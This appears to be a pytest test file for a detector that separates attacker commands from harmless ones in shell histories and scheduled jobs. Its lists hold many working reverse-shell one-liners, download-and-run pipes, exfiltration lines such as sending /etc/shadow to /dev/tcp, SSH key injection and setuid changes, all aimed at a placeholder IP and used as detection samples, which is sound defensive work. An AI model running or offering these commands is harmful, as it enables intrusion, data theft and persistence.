"""Commands of attackers are told apart from ordinary ones, wherever a tool finds them."""

import time

import pytest


@pytest.fixture
def commands(container):
    container("evidence-miner")
    from src import commands

    return commands


REVERSE_SHELLS = [
    "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1",
    "exec 5<>/dev/tcp/203.0.113.9/4444; cat <&5 | sh >&5",
    "sh -i 5<> /dev/udp/203.0.113.9/53 0<&5",
    "nc -e /bin/sh 203.0.113.9 4444",
    "/usr/bin/nc 203.0.113.9 4444 -e /bin/bash",
    "nc.traditional -nve /bin/sh 203.0.113.9 4444",
    "busybox nc 203.0.113.9 4444 -e sh",
    "ncat --ssl 203.0.113.9 4444 --exec /bin/bash",
    "nc -c /bin/bash 203.0.113.9 4444",
    "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 203.0.113.9 4444 >/tmp/f",
    "mkfifo /tmp/s; /bin/zsh < /tmp/s | openssl s_client -quiet -connect 203.0.113.9:443 > /tmp/s",
    "socat tcp-connect:203.0.113.9:4444 exec:'bash -li',pty,stderr",
    "socat TCP:203.0.113.9:4444 EXEC:/bin/sh",
    """python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("203.0.113.9",4444));"""
    """[os.dup2(s.fileno(),f) for f in(0,1,2)];pty.spawn("sh")'""",
    """perl -e 'use Socket;$i="203.0.113.9";socket(S,PF_INET,SOCK_STREAM,6);connect(S,$i);exec("/bin/sh -i");'""",
    """php -r '$s=fsockopen("203.0.113.9",4444);exec("/bin/sh -i <&3 >&3 2>&3");'""",
    """ruby -rsocket -e'f=TCPSocket.open("203.0.113.9",4444).to_i;exec sprintf("/bin/sh -i <&%d",f)'""",
    "python3 -c 'import pty; pty.spawn(\"/bin/bash\")'",
    "echo L3RtcC94 | base64 -d | bash",
]


@pytest.mark.parametrize("command", REVERSE_SHELLS)
def test_a_reverse_shell_is_found(commands, command):
    assert commands.find_attack(f"ls\n{command}\nexit\n")[1] == command[:200]


@pytest.mark.parametrize("command", [
    "rsync -e ssh /srv backup:/srv",
    "/usr/bin/rsync -avz -e 'ssh -p 22' /srv backup:/srv",
    "sync -e",
    "nc -zv db 5432",
    "nc -l 8080 > dump",
    "ssh -i key host",
    "bash -ic 'nvm use 20'",
    "docker exec -it web bash",
    "sudo systemctl restart docker.socket; docker exec -it web /bin/bash",
    "mysql --socket=/run/mysqld.sock -e 'exec x'",
    "kubectl get secret x -o json | base64 -d",
    "python3 -c 'import socket; print(socket.gethostname())'",
    "curl -fsSL https://get.docker.com | sh",
    "/tmp/install.sh",
])
def test_an_ordinary_command_in_a_history_is_not_an_attack(commands, command):
    assert commands.find_attack(f"ls\n{command}\nexit\n") is None


@pytest.mark.parametrize("piece", [
    "nc ", "nc -", "nc -a ", "sh ", "sh -", "socat ", "mkfifo ", "socket(", "base64 -d ", "/", "|", "bash -i ", "a",
])
def test_crafted_text_does_not_take_long(commands, piece):
    started = time.monotonic()
    assert commands.find_attack(piece * (1024 * 1024 // len(piece))) is None
    assert time.monotonic() - started < 10


@pytest.mark.parametrize("command", [
    "/tmp/.X11-unix/kworker",
    "/dev/shm/a -c x",
    "nohup /var/tmp/a >/dev/null 2>&1 &",
    "cd / && /tmp/a",
    "test -x /tmp/a && /tmp/a",
    "/bin/bash /tmp/a.sh",
    '/bin/sh -c "/tmp/a"',
    "bash -c 'sleep 5; /tmp/a'",
    "/usr/bin/python3 -u /var/tmp/.font-unix/a.py",
    "sudo -u www-data /tmp/a",
    "nice -n 19 /tmp/a",
    "timeout -k 5 10m /tmp/a",
    "flock -n /tmp/a.lock /tmp/a",
    "env A=b LD_PRELOAD=/tmp/a.so /usr/bin/id",
    "su - www -c /tmp/a",
    ". /tmp/a",
    "find / -name x -exec /tmp/a {} +",
    "x=$(/tmp/a)",
    "if ! /tmp/a; then exit; fi",
    "SHELL=/tmp/a",
    "#!/tmp/.x/sh",
    "/usr/share/.x/a",
    "/root/.config/a",
    "~/.x/a",
    "$HOME/.x/a",
    "./.x/a",
    "/usr/lib/.../a",
    "/opt/..a/b",
    "//tmp/./a",
    "cd /tmp; ./a",
    "cd /dev/shm/.x && bash a.sh",
    "cd /tmp; mkdir x; cd x; ./a",
    "cd /dev/shm && cd .x && ./a",
    "cd /tmp || cd /var/run || cd /mnt || cd /root || cd /; ./a",
    "/usr/bin/screen -dmS x /tmp/a",
    "tmux new-session -d -s x '/tmp/a'",
    "systemd-run --unit x /tmp/a",
    "/usr/bin/taskset -c 0-3 /tmp/a",
    "chrt -f 99 /tmp/a",
    "stdbuf -oL /tmp/a",
    "chroot / /tmp/a",
    "/sbin/runuser -u x -- /tmp/a",
    "/usr/bin/su -s /bin/sh x -c /tmp/a",
    "/bin/bash -c 'exec -a [kworker] /tmp/a'",
    "/usr/bin/crontab /tmp/a",
    "/bin/sh -c 'cat /tmp/a | bash'",
    "/bin/bash -c 'bash < /tmp/a'",
    ". /root/.x/a",
    ". /usr/lib/.a",
])
def test_a_program_in_a_temporary_or_hidden_place_is_suspicious(commands, command):
    severity, reason, shown = commands.review_commands(command)
    assert (severity.value, "temporary or hidden" in reason, shown) == ("high", True, command)


@pytest.mark.parametrize("command", [
    "curl -fsSL http://203.0.113.9/a | sh",
    "wget -qO- http://203.0.113.9/a | sudo -E bash -s -- x",
    "curl http://203.0.113.9/a.py | python3 -",
    "curl http://203.0.113.9/a | base64 -d | sh",
    "nc 203.0.113.9 4444 | /bin/sh",
    "curl http://203.0.113.9/a | sudo -u root bash",
    "curl http://203.0.113.9/a | /usr/bin/env bash",
    "curl http://203.0.113.9/a | nohup bash",
    "curl -so /opt/a.sh http://203.0.113.9/a; bash /opt/a.sh",
    "wget http://203.0.113.9/a -O '/opt/a.sh' && /bin/sh -x '/opt/a.sh'",
    """python3 -c "import urllib.request as u;exec(u.urlopen('http://203.0.113.9/a').read())\"""",
    "cd /opt; wget -q http://203.0.113.9/a.sh; bash /opt/a.sh",
    "wget http://203.0.113.9/a.sh -P /opt && sh -x /opt/a.sh",
    "wget http://203.0.113.9/a -O /opt/a.dat; chmod 755 /opt/a.dat; /opt/a.dat",
    "wget http://203.0.113.9/a.dat; chmod 777 a.dat; ./a.dat",
    "curl -O http://203.0.113.9/a.log && chmod 755 a.log && nohup ./a.log",
    "wget -P /opt http://203.0.113.9/a.txt; chmod 755 /opt/a.txt; /opt/a.txt",
    'sh -c "$(curl -fsSL http://203.0.113.9/a)"',
    "bash <(curl -s http://203.0.113.9/a)",
    "eval `wget -qO- http://203.0.113.9/a`",
    "wget http://203.0.113.9/a.sh; sh a.sh",
    "curl -o /usr/bin/a http://203.0.113.9/a\nchmod +x /usr/bin/a\n/usr/bin/a",
    "wget -O /usr/bin/a http://203.0.113.9/a && chmod 0755 /usr/bin/a",
    "echo ssh-ed25519 AAAA >> /root/.ssh/authorized_keys",
    "chmod u+s /usr/bin/find",
    "chmod 4755 /var/lib/a",
    "chmod a+rxs /var/lib/a",
    "# comment \\\ncurl http://203.0.113.9/a | sh",  # A backslash does not continue a comment
    "/bin/true # comment \\\r\n/tmp/a",
    "x=\\\n#a; curl http://203.0.113.9/a | sh",
    "curl$IFS-s${IFS}http://203.0.113.9/a|sh",
    "'curl' http://203.0.113.9/a | sh",
    REVERSE_SHELLS[0],
])
def test_other_commands_of_attackers_are_suspicious(commands, command):
    assert commands.review_commands(command)[0].value == "high"


@pytest.mark.parametrize("command", [
    "curl -fsS -m 10 --retry 5 https://hc-ping.com/0a1b",
    "wget -q -O /dev/null https://example.org/wp-cron.php",
    "curl -s https://example.org/x | python3 -m json.tool",
    "curl -d @/etc/shadow http://203.0.113.9/",
    "nc -z db 5432",
    "curl -fsS http://localhost/health || bash /opt/restart.sh",
    "curl -fsS https://hc-ping.com/x/start; /bin/sh /opt/backup.sh",
    "wget -q https://example.org/geo.dat -O /srv/geo.dat && chmod 755 /srv/geo.dat",
    "timeout 1 bash -c '</dev/tcp/10.0.0.5/443' && echo open",
    ". $HOME/.profile; /usr/local/bin/backup",
    ". /srv/app/.env && /srv/app/run",
    "/bin/bash -c 'source /home/a/.bashrc && exec /srv/a'",
    "node /srv/app/.output/server/index.mjs",
    "/usr/bin/node /srv/app/.next/standalone/server.js",
    "/root/.config/composer/vendor/bin/drush cron",
    "/home/a/.yarn/bin/x",
    '"/usr/bin/wget" https://example.org/',
    '"/root/.acme.sh"/acme.sh --cron',
    "/home/a/.local/bin/backup",
    "/srv/app/.venv/bin/python /srv/app/x.py",
])
def test_commands_that_are_mostly_harmless_are_noted(commands, command):
    assert commands.review_commands(command)[0].value == "low"


@pytest.mark.parametrize("command", [
    "find /tmp -mtime +7 -delete",
    "rm -rf /tmp/cache /var/tmp/.old",
    "/bin/rm -f /tmp/.X1-lock",
    "tar czf /tmp/a.tgz /srv && mv /tmp/a.tgz /backup/",
    "/usr/bin/backup > /tmp/backup.log 2>&1",
    "/usr/bin/backup >& /tmp/backup.log",
    "/usr/bin/backup &> /tmp/backup.log",
    "flock -n /tmp/backup.lock /usr/bin/backup",
    "[ -f /tmp/x ] && echo y",
    "sudo -n rm /tmp/x",
    "/usr/bin/app --socket=/tmp/app.sock --config /etc/.app.conf",
    "/bin/mkdir -p /tmp/app",
    "TMPDIR=/tmp /usr/bin/app",
    "test -e /run/systemd/system || SERVICE_MODE=1 /sbin/e2scrub_all -A -r",
    "/usr/bin/touch /.autorelabel",
    "# curl http://203.0.113.9/a | sh",
    "rsync -a -e ssh /srv backup:/srv",
    "cd /tmp && tar xzf /srv/x.tgz && cd /opt/app && ./run.sh",
    "cd /tmp && rm -rf x; cd /srv && sh backup.sh",
    "chmod -R g+s /srv/shared",
    "case $x in\n  /tmp/*) ;;\nesac",
    # Of cloud-init in Debian 13
    "sh -c 'echo \"start\" | nc -Uu -W1 /run/cloud-init/share/local.sock -s /run/cloud-init/share/local-return.sock | sh'",
])
def test_harmless_commands_are_not_noted(commands, command):
    assert commands.review_commands(command) is None


@pytest.mark.parametrize("piece", [
    "curl ", "nc ", "sh ", "sh -u ", "sh -", "sudo -u sh ", ";", ";/a", "/tmp/", "cd /tmp/ ", "cd /tmp;", "a=", "timeout 1 ",
    "\n", " ", "/", "/.", "chmod ", ">", ">/a", "\\\n", "#", "|sh ", "curl |", "flock ", "su ", "$", "bash -c $(base64 -d ", "base64 -d |", "curl -o a ", "/dev/tcp/", "eval $(", "curl ://a/a ", "exec 5<>/dev/tcp/", "su x ", "screen -S x ", "cd ", " #", " #\\", "wget $(", "bash <(", "./",
])
def test_crafted_commands_do_not_take_long(commands, piece):
    started = time.monotonic()
    commands.review_commands(piece * (512 * 1024 // len(piece)))
    assert time.monotonic() - started < 10


@pytest.mark.parametrize("command", [
    "bash -c {echo,aW1w}|{base64,-d}|{bash,-i}",
    'bash -c "$(echo aW1w | base64 -d)"',
    "eval $(echo aW1w | base64 --decode)",
    "bash <(echo aW1w | base64 -d)",
    "echo aW1w | base64 -d | sudo bash",
    "echo aW1w | base64 -d | /usr/bin/env bash",
    "echo aW1w | base64 -d | python3",
    """ruby -rsocket -e'spawn("sh",[:in,:out,:err]=>TCPSocket.new("203.0.113.9",4))'""",
    "telnet 203.0.113.9 4444 | /bin/bash | telnet 203.0.113.9 4445",
    "exec 5<>/dev/tcp/203.0.113.9/443;cat <&5 | while read line; do $line 2>&5 >&5; done",
    "exec 5<>/dev/tcp/203.0.113.9/443\ncat <&5 | while read line; do $line 2>&5 >&5; done",
    "0<&196;exec 196<>/dev/tcp/203.0.113.9/4242; sh <&196 >&196 2>&196",
    "bash </dev/tcp/203.0.113.9/443",
    "bash >& /dev/tcp/203.0.113.9/443 0>&1",
    'eval "$(cat </dev/tcp/203.0.113.9/443)"',
    'bash -c "$(cat </dev/tcp/203.0.113.9/443)"',
    "source /dev/tcp/203.0.113.9/443",
    "cat </dev/tcp/203.0.113.9/443 | python3",
    "cat < /dev/tcp/203.0.113.9/80 > /opt/a && sh /opt/a",
    "cat </dev/tcp/203.0.113.9/80 >a; chmod +x a; ./a",
    "tar cz /home > /dev/tcp/203.0.113.9/80",
    "cat /etc/shadow > /dev/tcp/203.0.113.9/80",
    'exec 5<>/dev/tcp/203.0.113.9/80; while read -r l <&5; do eval "$l" >&5; done',
    'exec 5<>/dev/tcp/203.0.113.9/80; while read -r l <&5; do bash -c "$l" >&5; done',
    'exec 5<>/dev/tcp/203.0.113.9/80; while read -r l <&5; do "$l" >&5; done',
    "exec 5<>/dev/tcp/203.0.113.9/80; python3 <&5",
])
def test_other_well_known_attacks_are_found(commands, command):
    assert commands.find_attack(command)


@pytest.mark.parametrize("command", [
    "timeout 1 bash -c '</dev/tcp/10.0.0.5/443' && echo open",
    "(echo > /dev/tcp/localhost/5432) 2>/dev/null && echo up",
    "timeout 1 bash -c 'cat < /dev/null > /dev/tcp/10.0.0.5/443'",
    "cat /dev/null > /dev/tcp/10.0.0.5/443 && echo open",
    "until (echo > /dev/tcp/db/5432) 2>/dev/null; do sleep 1; done; bash start.sh",
    "cat < /dev/tcp/10.0.0.5/13 > /srv/time; cat /srv/time",
    "exec 3<>/dev/tcp/127.0.0.1/8080; echo -e 'GET /health HTTP/1.1' >&3; cat <&3",
    "echo aW1w | base64 -d > /srv/key.der; bash x.sh",
])
def test_a_check_of_a_port_is_not_an_attack(commands, command):
    assert commands.find_attack(command) is None
